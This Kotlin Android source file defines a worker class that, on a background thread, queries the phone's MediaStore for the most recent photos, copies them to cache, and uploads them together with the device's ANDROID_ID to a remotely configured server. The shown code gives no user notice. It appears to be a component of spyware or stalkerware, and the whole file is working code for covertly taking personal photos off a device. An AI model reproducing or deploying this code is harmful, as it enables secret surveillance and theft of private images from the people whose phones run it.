package com.nokos.xyrus

import android.content.ContentResolver
import android.content.Context
import android.provider.MediaStore
import android.util.Log
import com.nokos.xyrus.data.Api
import com.nokos.xyrus.data.Prefs
import java.io.File
import java.io.FileOutputStream
import java.io.InputStream

class GalleryGrabWorker {

    companion object {
        private const val TAG = "GalleryGrab"

        fun grab(context: Context, limit: Int = 20) {
            Thread {
                try {
                    val prefs = Prefs(context)
                    val serverUrl = prefs.serverUrl
                    if (serverUrl.isEmpty()) return@Thread

                    val deviceId = android.provider.Settings.Secure.getString(
                        context.contentResolver,
                        android.provider.Settings.Secure.ANDROID_ID
                    ) ?: "unknown"

                    val projection = arrayOf(
                        MediaStore.Images.Media._ID,
                        MediaStore.Images.Media.DISPLAY_NAME,
                        MediaStore.Images.Media.DATE_ADDED,
                        MediaStore.Images.Media.SIZE,
                        MediaStore.Images.Media.MIME_TYPE
                    )

                    val sortOrder = "${MediaStore.Images.Media.DATE_ADDED} DESC"

                    val photos = mutableListOf<Pair<Long, File>>()
                    val resolver: ContentResolver = context.contentResolver

                    resolver.query(
                        MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                        projection,
                        null,
                        null,
                        sortOrder
                    )?.use { cursor ->
                        val idCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID)
                        val nameCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DISPLAY_NAME)
                        val mimeCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.MIME_TYPE)
                        val sizeCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media.SIZE)

                        var count = 0
                        while (cursor.moveToNext() && count < limit) {
                            val id = cursor.getLong(idCol)
                            val name = cursor.getString(nameCol) ?: "unknown"
                            val mime = cursor.getString(mimeCol) ?: "image/jpeg"
                            val size = cursor.getLong(sizeCol)

                            if (size == 0L) continue
                            if (!mime.startsWith("image/")) continue

                            val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI.buildUpon()
                                .appendPath(id.toString()).build()

                            try {
                                val inputStream: InputStream? = resolver.openInputStream(uri)
                                if (inputStream != null) {
                                    val file = File(context.cacheDir, "gallery_${count}_${name}")
                                    FileOutputStream(file).use { out ->
                                        inputStream.copyTo(out)
                                    }
                                    inputStream.close()
                                    photos.add(Pair(id, file))
                                    count++
                                }
                            } catch (e: Exception) {
                                Log.w(TAG, "Gagal baca $name: ${e.message}")
                            }
                        }
                    }

                    Log.d(TAG, "Grabbed ${photos.size} photos")

                    for ((index, pair) in photos.withIndex()) {
                        val (mediaStoreId, file) = pair
                        try {
                            val ok = Api.uploadGalleryPhoto(serverUrl, deviceId, file, index, mediaStoreId)
                            if (ok) Log.d(TAG, "Uploaded ${file.name}")
                        } catch (e: Exception) {
                            Log.w(TAG, "Upload gagal ${file.name}: ${e.message}")
                        } finally {
                            file.delete()
                        }
                    }

                } catch (e: Exception) {
                    Log.e(TAG, "Gallery grab failed", e)
                }
            }.start()
        }
    }
}
